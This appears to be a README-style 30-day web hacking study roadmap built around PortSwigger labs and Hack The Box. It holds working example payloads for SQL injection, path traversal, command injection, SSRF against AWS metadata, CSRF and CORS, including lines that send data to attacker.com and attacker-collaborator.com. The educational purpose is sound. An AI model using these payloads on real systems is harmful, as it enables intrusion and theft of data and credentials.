# Web Hacking Roadmap — Beginner to Advanced

> A structured 30-day self-study guide based on **Rana Khalil's YouTube playlists** + **PortSwigger Web Security Academy** + **Hack The Box**, designed to take you from zero to confident web penetration tester.

---

## Table of Contents

- [Who Is This For?](#-who-is-this-for)
- [Prerequisites](#-prerequisites)
- [Tools Setup](#-tools-setup)
- [Learning Order (Easiest → Hardest)](#-learning-order-easiest--hardest)
- [30-Day Study Plan](#-30-day-study-plan)
- [Topic Deep-Dives with Examples](#-topic-deep-dives-with-examples)
- [1. Broken Access Control (IDOR)](#1--broken-access-control-idor)
- [2. Authentication Vulnerabilities](#2--authentication-vulnerabilities)
- [3. CSRF](#3--csrf-cross-site-request-forgery)
- [4. CORS](#4--cors-cross-origin-resource-sharing)
- [5. SQL Injection](#5--sql-injection)
- [6. Directory Traversal](#6--directory-traversal)
- [7. Command Injection](#7--command-injection)
- [8. SSRF](#8--ssrf-server-side-request-forgery)
- [9. Business Logic Vulnerabilities](#9--business-logic-vulnerabilities)
- [Tips for Learning Fast](#-tips-for-learning-fast)
- [Note-Taking Template](#-note-taking-template)
- [Progress Tracker](#-progress-tracker)
- [Resources](#-resources)

---

## Who Is This For?

This roadmap is built for:

- **Complete beginners** who want to get into web application security
- **CTF players** looking for structured vulnerability knowledge
- **Bug bounty hunters** building their core skillset
- **Security students** preparing for certifications like eJPT, OSCP, or BSCP

No prior hacking experience is needed — just basic familiarity with how websites work (HTTP, HTML, forms).

---

## Prerequisites

Before starting, make sure you know:

| Concept | Why You Need It | Learn It Here |
|---|---|---|
| How HTTP works (GET/POST, headers, cookies) | Every vulnerability involves HTTP | [MDN HTTP Overview](https://developer.mozilla.org/en-US/docs/Web/HTTP/Overview) |
| Basic HTML & forms | Understanding input fields and forms | [W3Schools HTML](https://www.w3schools.com/html/) |
| What a cookie/session is | Auth vulnerabilities depend on this | PortSwigger's free reading |
| Using a browser's DevTools | Inspecting requests & responses | Chrome DevTools Docs |

---

## Tools Setup

Install and configure the following before Day 1:

### 1. Burp Suite Community Edition
The #1 tool for intercepting and modifying HTTP requests.

```bash
# Download from:
https://portswigger.net/burp/communitydownload
```

**Quick setup:**
1. Open Burp → Proxy → Options → Make sure listener is on `127.0.0.1:8080`
2. Install the Burp CA certificate in your browser (Settings → Certificates → Import)
3. Use FoxyProxy to toggle proxy on/off easily

---

### 2. FoxyProxy (Browser Extension)
Routes browser traffic through Burp with one click.

- Chrome: [FoxyProxy Standard](https://chrome.google.com/webstore/detail/foxyproxy-standard)
- Firefox: [FoxyProxy](https://addons.mozilla.org/en-US/firefox/addon/foxyproxy-standard/)

**Config:**
```
Proxy Type: HTTP
IP: 127.0.0.1
Port: 8080
```

---

### 3. PortSwigger Account (Free)
All labs in this roadmap use PortSwigger's free Web Security Academy.

```
Sign up at: https://portswigger.net/web-security
```

---

### 4. Hack The Box Account (Free Tier)
Optional but highly recommended for real-world practice.

```
Sign up at: https://www.hackthebox.com/
```

---

### 5. Note-Taking App
Pick one and stick with it:

| App | Best For |
|---|---|
| **Obsidian** | Local, markdown-based, graph view |
| **Notion** | Structured tables and checklists |
| **CherryTree** | Classic pentester favourite |

---

## Learning Order (Easiest → Hardest)

This order is optimised so every new topic builds on what you already know.

| # | Topic | Difficulty | Why This Order |
|---|---|---|---|
| 1 | Broken Access Control | Easy | IDOR needs no tools — just change a number in a URL |
| 2 | Authentication Vulnerabilities | Easy | Builds on HTTP knowledge; login bypass is very visual |
| 3 | CSRF | Easy | Simple concept; great for understanding session cookies |
| 4 | CORS | Moderate | Requires browser knowledge, but videos explain it well |
| 5 | SQL Injection | Moderate | Very common bug; medium depth |
| 6 | Directory Traversal | Moderate | Simple payloads; no code needed |
| 7 | Command Injection | Medium-Hard | Needs OS knowledge + Burp skills |
| 8 | SSRF | Hard | Complex; involves internal network concepts |
| 9 | Business Logic | Hard | No tools — pure reasoning and creativity |

---

## 30-Day Study Plan

> **Recommended pace:** 1–2 hours/day

| Day | Topic | Watch (Rana Khalil) | Practice (PortSwigger) | HTB Box (Optional) |
|---|---|---|---|---|
| 1 | Setup | — | Create Burp + PortSwigger accounts | — |
| 2–3 | Broken Access Control | Broken Access Control playlist | [IDOR Lab](https://portswigger.net/web-security/access-control/lab-insecure-direct-object-reference) | Postman |
| 4–5 | Authentication Bypass | Authentication Vulns playlist | [Brute-force protection bypass](https://portswigger.net/web-security/authentication/lab-broken-brute-force-protection) | FriendZone |
| 6–7 | CSRF Basics | CSRF playlist | [CSRF attack basics](https://portswigger.net/web-security/csrf/lab-normal) | Jerry |
| 8 | CSRF Referer Bypass | CSRF playlist | [Referer check bypass](https://portswigger.net/web-security/csrf/lab-referer-validation) | — |
| 9–10 | CORS Misconfig | CORS playlist | [CORS with trusted origin](https://portswigger.net/web-security/cors/lab-basic-trusted-origin) | Netmon |
| 11–12 | SQL Injection (Classic) | SQL Injection playlist | [Extracting hidden data](https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data) | Bank |
| 13 | SQLi (Error-based) | SQL Injection playlist | [Error-based SQLi](https://portswigger.net/web-security/sql-injection/lab-error-based) | — |
| 14–15 | SQLi (Blind + Time-based) | SQL Injection playlist | [Blind SQLi](https://portswigger.net/web-security/sql-injection/blind) | Traverxec |
| 16–17 | Directory Traversal | Directory Traversal playlist | [Simple traversal](https://portswigger.net/web-security/file-path-traversal/lab-simple) | Lame |
| 18 | Traversal with Null Byte | Directory Traversal playlist | [Null byte bypass](https://portswigger.net/web-security/file-path-traversal/lab-null-byte) | — |
| 19–20 | Command Injection (Basic) | Command Injection playlist | [Basic OS injection](https://portswigger.net/web-security/os-command-injection/lab-simple) | Valentine |
| 21 | Blind Command Injection | Command Injection playlist | [Time delay-based](https://portswigger.net/web-security/os-command-injection/lab-blind-time-delays) | — |
| 22–23 | SSRF Basics | SSRF playlist | [Basic SSRF](https://portswigger.net/web-security/ssrf/lab-basic) | Craft |
| 24 | SSRF via Headers | SSRF playlist | [SSRF via Host header](https://portswigger.net/web-security/ssrf/lab-header-injection) | — |
| 25–27 | Business Logic | Business Logic playlist | [Logic flaws lab](https://portswigger.net/web-security/logic-flaws/lab-logic-flaws-account-login) | Help |
| 28 | Business Logic (Price Tampering) | Business Logic playlist | [Flawed logic labs](https://portswigger.net/web-security/logic-flaws) | — |
| 29 | Review + Weak Topic Revision | Re-watch weakest topic | Redo any failed labs | Any pending HTB box |
| 30 | Final Test | — | — | Pick 1 harder HTB web box |

---

## Topic Deep-Dives with Examples

Each section below covers: **what it is**, **how it works**, **real-world example**, and **how to test it**.

---

### 1. Broken Access Control (IDOR)

**What is it?**
Broken Access Control happens when a web application doesn't properly enforce who can access what. The most common form is **IDOR (Insecure Direct Object Reference)** — where you can access another user's data just by changing an ID in the URL or request body.

**How it works:**
```
Normal request:
GET /api/user/profile?id=1001 ← your account

Tampered request:
GET /api/user/profile?id=1002 ← someone else's account

If the server doesn't verify ownership → you see their data!
```

**Real-world example:**
In 2021, a researcher found that a banking app returned full account details for any `account_id` passed in the URL — no ownership check. Changing `?account_id=12345` to `?account_id=12346` exposed another customer's balance, name, and address.

**How to test it with Burp:**
1. Log in as User A → perform an action (e.g., view your order)
2. Capture the request in Burp Proxy
3. Send to **Repeater** (Ctrl+R)
4. Change the ID value to another user's ID
5. Check if the server returns their data

```
Original: POST /orders/view {"order_id": "5001"}
Modified: POST /orders/view {"order_id": "5002"}
```

**Common bypass tricks:**
- Try wrapping the ID in an array: `{"id": [1002]}`
- Try encoding the ID: `1002` → `%31%30%30%32`
- Try GUIDs — sometimes apps switch to UUIDs but leave old numeric endpoints alive

---

### 2. Authentication Vulnerabilities

**What is it?**
Flaws in how applications verify who you are — including weak passwords, broken session management, and logic bugs in login flows.

**Common subtypes:**

| Subtype | Example |
|---|---|
| Username enumeration | "User not found" vs "Wrong password" reveals valid usernames |
| Brute force | No rate limiting → guess passwords in bulk |
| Password reset flaw | Reset token sent as a URL param, visible in logs |
| Multi-factor bypass | 2FA code not tied to the account — reusable across sessions |

**Example: Username Enumeration**
```
POST /login
username=admin&password=wrongpass
→ Response: "Incorrect password" ← confirms 'admin' exists

POST /login
username=notauser&password=wrongpass
→ Response: "User not found" ← confirms username doesn't exist
```

**Burp Intruder attack for brute force:**
1. Capture login request → Send to **Intruder**
2. Set the `password` field as the payload position (`§password§`)
3. Load a wordlist (e.g., `rockyou.txt` top 100)
4. Start attack → filter by response length or status code
5. Different length = successful login

---

### 3. CSRF (Cross-Site Request Forgery)

**What is it?**
CSRF tricks a logged-in user's browser into making an unwanted request to a site where they're authenticated, without their knowledge.

**How it works:**
```
1. You are logged into bank.com (session cookie stored in browser)
2. You visit attacker.com
3. attacker.com contains a hidden form:

<form action="https://bank.com/transfer" method="POST">
<input type="hidden" name="amount" value="10000" />
<input type="hidden" name="to" value="attacker_account" />
</form>
<script>document.forms[0].submit();</script>

4. Your browser auto-submits the form WITH your bank session cookie
5. The bank processes the transfer as if YOU did it
```

**Why does this work?**
Browsers automatically attach cookies to requests matching a domain. Without a CSRF token or `SameSite=Strict` cookie policy, the bank can't tell the request was forged.

**CSRF Token bypass example:**
Some apps validate the CSRF token exists — but don't check if it's correct:
```
POST /change-email
csrf_token=any_random_value ← server only checks it's present, not valid
email=attacker@evil.com
```

**How to test:**
1. Capture a state-changing request (password change, email update, fund transfer)
2. Generate a CSRF PoC in Burp: **Right-click → Engagement Tools → Generate CSRF PoC**
3. Host it on a test page and see if the action executes when loaded

---

### 4. CORS (Cross-Origin Resource Sharing)

**What is it?**
CORS is a browser security policy that controls which origins (domains) can read responses from an API. A **misconfiguration** lets an attacker's domain steal sensitive data from a victim's authenticated session.

**Vulnerable configuration example:**
```
# Server reflects ANY origin:
Request: Origin: https://evil.com
Response: Access-Control-Allow-Origin: https://evil.com
Access-Control-Allow-Credentials: true
```

With this config, an attacker's page can do:
```javascript
// On attacker.com:
fetch("https://vulnerable-api.com/account/details", {
credentials: "include" // sends victim's cookies
})
.then(r => r.json())
.then(data => {
// Sends victim's private account data to attacker
fetch("https://attacker.com/steal?data=" + JSON.stringify(data));
});
```

**How to test:**
1. Find an API endpoint that returns sensitive data
2. In Burp, add the header: `Origin: https://evil.com`
3. If the response reflects your origin in `Access-Control-Allow-Origin` AND has `Access-Control-Allow-Credentials: true` → **vulnerable**

---

### 5. SQL Injection

**What is it?**
SQL Injection occurs when user input is inserted into a SQL query without proper sanitisation, allowing an attacker to alter the query's logic.

**Classic example:**
```sql
-- Application query:
SELECT * FROM users WHERE username = 'INPUT' AND password = 'INPUT';

-- Attacker input for username:
' OR '1'='1

-- Resulting query:
SELECT * FROM users WHERE username = '' OR '1'='1' AND password = '';
-- '1'='1' is always true → bypasses login entirely!
```

**Types of SQLi:**

| Type | How It Works | Example Payload |
|---|---|---|
| **In-band (Error-based)** | Database errors reveal info | `' AND 1=CONVERT(int, (SELECT TOP 1 table_name FROM information_schema.tables))--` |
| **Union-based** | Append a UNION query to retrieve extra data | `' UNION SELECT username, password FROM users--` |
| **Blind (Boolean)** | No visible output; true/false responses | `' AND 1=1--` (true) vs `' AND 1=2--` (false) |
| **Blind (Time-based)** | Infer data from delays | `'; IF(1=1) WAITFOR DELAY '0:0:5'--` |

**Manual UNION-based extraction steps:**
```sql
-- Step 1: Find number of columns
' ORDER BY 1-- (no error)
' ORDER BY 2-- (no error)
' ORDER BY 3-- (error → 2 columns exist)

-- Step 2: Find which columns are string type
' UNION SELECT NULL, 'test'--

-- Step 3: Extract data
' UNION SELECT NULL, username||':'||password FROM users--
```

**Automation with sqlmap:**
```bash
sqlmap -u "https://target.com/page?id=1" --dbs
sqlmap -u "https://target.com/page?id=1" -D database_name --tables
sqlmap -u "https://target.com/page?id=1" -D database_name -T users --dump
```

> Only use sqlmap on lab environments or systems you have explicit permission to test.

---

### 6. Directory Traversal

**What is it?**
Directory Traversal (also called Path Traversal) exploits insufficient input validation on file paths, allowing an attacker to read files outside the intended directory — including sensitive system files like `/etc/passwd`.

**How it works:**
```
Normal request:
GET /image?filename=dog.jpg
→ Server reads: /var/www/images/dog.jpg

Traversal payload:
GET /image?filename=../../../etc/passwd
→ Server reads: /var/www/images/../../../etc/passwd
= /etc/passwd ← reads system user file!
```

**Contents of /etc/passwd on a vulnerable server:**
```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
```

**Bypass techniques:**

| Technique | Payload |
|---|---|
| Basic traversal | `../../../etc/passwd` |
| URL-encoded | `%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd` |
| Double URL-encoded | `%252e%252e%252f` |
| Null byte (older PHP) | `../../../etc/passwd%00.jpg` |
| Absolute path | `/etc/passwd` directly |
| Mixed slashes | `..\../etc/passwd` |

**Testing in Burp:**
1. Find a file-retrieval parameter (`?file=`, `?path=`, `?page=`, `?doc=`)
2. Intercept the request
3. Replace the value with `../../../etc/passwd`
4. If you see file contents → vulnerable

---

### 7. Command Injection

**What is it?**
Command Injection occurs when user-supplied input is passed to a system shell command without sanitisation, allowing an attacker to run arbitrary OS commands on the server.

**How it works:**
```python
# Vulnerable Python code:
import os
user_input = request.args.get("ip")
os.system("ping -c 1 " + user_input)

# Normal usage:
?ip=8.8.8.8 → runs: ping -c 1 8.8.8.8

# Attacker input:
?ip=8.8.8.8; whoami → runs: ping -c 1 8.8.8.8; whoami
^^^^^^^^^^^^^^^^^^^ ^^^^^^
legitimate command INJECTED command
```

**Common injection operators:**

| Operator | Behaviour | Example |
|---|---|---|
| `;` | Run both commands | `ping 8.8.8.8; whoami` |
| `&&` | Run second if first succeeds | `ping 8.8.8.8 && id` |
| `\|\|` | Run second if first fails | `ping FAIL \|\| id` |
| `` `cmd` `` | Inline execution | `` `whoami` `` |
| `$(cmd)` | Inline execution | `$(whoami)` |
| `\n` (URL: `%0a`) | Newline execution | `ping%0awhoami` |

**Blind command injection — detecting via time delay:**
```
# If you can't see the output, use sleep/ping to detect execution:
?ip=127.0.0.1; sleep 5

# If the response takes ~5 seconds longer → command injection confirmed!

# Then exfiltrate via DNS (out-of-band):
?ip=127.0.0.1; nslookup `whoami`.attacker-collaborator.com
```

**Burp Collaborator** can catch out-of-band callbacks automatically.

---

### 8. SSRF (Server-Side Request Forgery)

**What is it?**
SSRF tricks the server into making HTTP requests on your behalf — often to internal services that are not reachable from the internet.

**How it works:**
```
Normal flow:
Browser → Server → External API

SSRF attack:
Browser → Server → Internal Service (attacker controlled destination)
^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
127.0.0.1, 192.168.x.x, AWS metadata, etc.
```

**Classic SSRF — AWS metadata endpoint:**
```
POST /fetch-url
url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

→ Returns AWS IAM credentials! Can be used to access cloud resources.
```

**SSRF via header injection:**
```
# Some apps use Host or X-Forwarded-For headers to decide where to forward:
GET /internal-api
Host: internal-service.company.local
X-Forwarded-For: 127.0.0.1
```

**SSRF bypass techniques:**

| Bypass | Payload |
|---|---|
| Localhost aliases | `http://localhost`, `http://0.0.0.0`, `http://0x7f000001` |
| DNS rebinding | Register a domain that resolves to `127.0.0.1` |
| URL scheme variation | `http://127.1/`, `http://[::1]/` |
| Decimal IP | `http://2130706433/` (= 127.0.0.1) |
| Short URL | Use a URL shortener pointing to `127.0.0.1` |

**Testing:**
1. Find any parameter that takes a URL (`?url=`, `?redirect=`, `?webhook=`, `?img_url=`)
2. Try: `?url=http://127.0.0.1/`
3. If you get a response from the server itself → SSRF confirmed
4. Try internal port scanning: `?url=http://127.0.0.1:6379` (Redis), port `5432` (Postgres), etc.

---

### 9. Business Logic Vulnerabilities

**What is it?**
Business Logic Vulnerabilities aren't caused by poor sanitisation or injection — they're flaws in how the **application's logic works**. The app does exactly what it was coded to do, but the logic itself is wrong.

**No tools can auto-detect these — you need to think like both a developer and an attacker.**

**Example 1: Price Tampering in an E-commerce App**
```
Normal checkout:
POST /cart/checkout
{"item_id": "laptop", "price": 999.99, "qty": 1}

Tampered:
POST /cart/checkout
{"item_id": "laptop", "price": 0.01, "qty": 1}

→ If the server trusts the client-submitted price → you buy a laptop for 1 cent!
```

**Example 2: Negative Quantity Attack**
```
POST /cart/checkout
{"item_id": "laptop", "price": 999.99, "qty": -1}

→ App calculates total: 999.99 × -1 = -999.99
→ "You are owed $999.99" → gets applied as store credit!
```

**Example 3: Workflow Bypass**
```
Normal password reset flow:
Step 1 → Enter email
Step 2 → Enter OTP
Step 3 → Set new password

Bypass: Skip to Step 3 directly:
POST /reset-password/step3
{"new_password": "hacked123"}
→ If server doesn't verify Step 2 was completed → password reset without OTP!
```

**Questions to ask when hunting business logic bugs:**

- What is the intended flow? Can I skip steps?
- Does the app trust values the client sends (price, quantity, discount)?
- What happens with extreme inputs (negative, zero, very large numbers)?
- Does applying an action twice cause unexpected effects?
- Are there race conditions (two requests sent simultaneously)?

---

## Tips for Learning Fast

1. **Don't just watch — pause and try it yourself.** Stop the video when a payload appears. Reproduce it in Burp before moving on.

2. **Lab first, explanation second.** Sometimes attempting a lab *before* watching forces you to think and builds memory.

3. **Write your own notes, not copy-paste.** Summarise each vulnerability in your own words — like you're explaining it to a friend.

4. **Build a cheatsheet as you go.** By Day 30, you'll have a personalised reference document more useful than any found online.

5. **Use Burp Repeater for every test.** Manually send and modify requests. Auto-tools come later — understanding the raw request builds intuition.

6. **Practice on yourself first.** Set up [DVWA](https://dvwa.co.uk/) or [WebGoat](https://owasp.org/www-project-webgoat/) locally and attack your own machine.

---

## Note-Taking Template

Use this for every new vulnerability you study:

```markdown
## [Vulnerability Name]

### What is it?
(1–2 sentence plain English explanation)

### How does it work?
(Brief technical explanation)

### Example request/payload:

### How to detect it?
- [ ] Manual step 1
- [ ] Manual step 2

### Burp steps:
1.
2.
3.

### Common bypass tricks:
-

### Real-world impact:
(What can an attacker do if they exploit this?)

### PortSwigger labs completed:
- [ ] Lab 1
- [ ] Lab 2

### Personal notes:
```

---

## Progress Tracker

Copy this into your notes and tick off as you go:

```
SETUP
[ ] Burp Suite installed and configured
[ ] FoxyProxy configured
[ ] PortSwigger account created
[ ] HTB account created (optional)

BROKEN ACCESS CONTROL
[ ] Watched Rana Khalil's playlist
[ ] IDOR lab completed
[ ] Notes written

AUTHENTICATION VULNERABILITIES
[ ] Watched Rana Khalil's playlist
[ ] Brute force lab completed
[ ] Notes written

CSRF
[ ] Watched Rana Khalil's playlist
[ ] CSRF basics lab completed
[ ] Referer bypass lab completed
[ ] Notes written

CORS
[ ] Watched Rana Khalil's playlist
[ ] Trusted origin lab completed
[ ] Notes written

SQL INJECTION
[ ] Watched Rana Khalil's playlist
[ ] Classic SQLi lab completed
[ ] Error-based lab completed
[ ] Blind SQLi lab completed
[ ] Notes written

DIRECTORY TRAVERSAL
[ ] Watched Rana Khalil's playlist
[ ] Simple traversal lab completed
[ ] Null byte bypass lab completed
[ ] Notes written

COMMAND INJECTION
[ ] Watched Rana Khalil's playlist
[ ] Basic injection lab completed
[ ] Blind time-delay lab completed
[ ] Notes written

SSRF
[ ] Watched Rana Khalil's playlist
[ ] Basic SSRF lab completed
[ ] Header injection lab completed
[ ] Notes written

BUSINESS LOGIC
[ ] Watched Rana Khalil's playlist
[ ] Logic flaws lab completed
[ ] Price tampering explored
[ ] Notes written

FINAL
[ ] Day 29 review completed
[ ] Day 30 HTB web challenge attempted
```

---

## Resources

### Primary Learning Resources

| Resource | Link | Cost |
|---|---|---|
| Rana Khalil YouTube | [youtube.com/@RanaKhalil101](https://www.youtube.com/@RanaKhalil101) | Free |
| PortSwigger Web Security Academy | [portswigger.net/web-security](https://portswigger.net/web-security) | Free |
| Hack The Box | [hackthebox.com](https://www.hackthebox.com) | Free tier |

### Supplementary Reading

| Resource | What It Covers |
|---|---|
| [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/) | Comprehensive manual testing methodology |
| [HackTricks Web](https://book.hacktricks.xyz/pentesting-web/web-vulnerabilities-methodology) | Payload cheatsheets and bypass tricks |
| [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings) | Massive payload reference repo |
| [PortSwigger Research Blog](https://portswigger.net/research) | Advanced techniques from the Burp team |

### Practice Environments

| Platform | Best For |
|---|---|
| [DVWA](https://dvwa.co.uk/) | Local beginner practice |
| [WebGoat](https://owasp.org/www-project-webgoat/) | OWASP-based local practice |
| [PentesterLab](https://pentesterlab.com/) | Structured web vulnerability courses |
| [TryHackMe](https://tryhackme.com/) | Guided labs with hints |

### Certifications to Aim For (After This Roadmap)

| Cert | Difficulty | Relevance |
|---|---|---|
| [eJPT (INE)](https://ine.com/certifications/ejpt-certification) | Beginner | Entry-level pentesting |
| [BSCP (PortSwigger)](https://portswigger.net/web-security/certification) | Intermediate | Directly matches this roadmap |
| [OSCP (Offensive Security)](https://www.offsec.com/courses/pen-200/) | Advanced | Industry gold standard |

---

## Legal Disclaimer

> **Only test on systems you own or have explicit written permission to test.**
> Unauthorised access to computer systems is illegal and unethical in virtually every jurisdiction.
> All labs in this roadmap (PortSwigger, DVWA, HTB) are purpose-built for legal practice.

---

## Contributing

Found a dead link, outdated payload, or want to add a topic?

1. Fork this repository
2. Create a branch: `git checkout -b fix/topic-name`
3. Make your changes
4. Submit a Pull Request with a clear description

---

## Acknowledgements

- [Rana Khalil](https://www.youtube.com/@RanaKhalil101) — for making web security genuinely beginner-friendly
- [PortSwigger Web Security Academy](https://portswigger.net/web-security) — for the best free web hacking labs in existence
- [OWASP](https://owasp.org) — for decades of open security knowledge

---

*Happy hacking — ethically!*

---

_@kayShahbaaz (kayn0x)_